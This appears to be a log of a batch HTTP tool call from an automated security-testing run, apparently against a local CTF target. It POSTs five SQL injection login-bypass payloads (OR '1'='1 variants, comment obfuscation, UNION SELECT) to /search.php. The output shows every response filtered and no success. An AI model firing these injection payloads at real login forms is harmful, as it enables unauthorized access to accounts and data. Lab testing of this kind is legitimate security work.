# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EOoOaCrRNxlD5OpFRshAW5uAJs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
body: |-
    username=admin' OR '1'='1
    username=admin' oR '1'='1
    username=admin'/**/OR/**/'1'='1
    username=admin' UNION SELECT 1,2,3
    username=admin'||(SELECT 1 FROM dual WHERE 1=1)
concurrent: 5
content-type: application/x-www-form-urlencoded
delay-seconds: 0
exclude-size: 77-77
https: auto
keyword: flag
max-body-size: 4096
method: POST
paths: |-
    /search.php
    /search.php
    /search.php
    /search.php
    /search.php
redirect-times: 3
regexp-match: (?i)(flag|welcome|success|dashboard|beta|admin)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] === Batch Request Summary ===
[info] Total: 5, Success: 0, Filtered: 5, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4020307851.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 0
Filtered: 5
Errors: 0


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
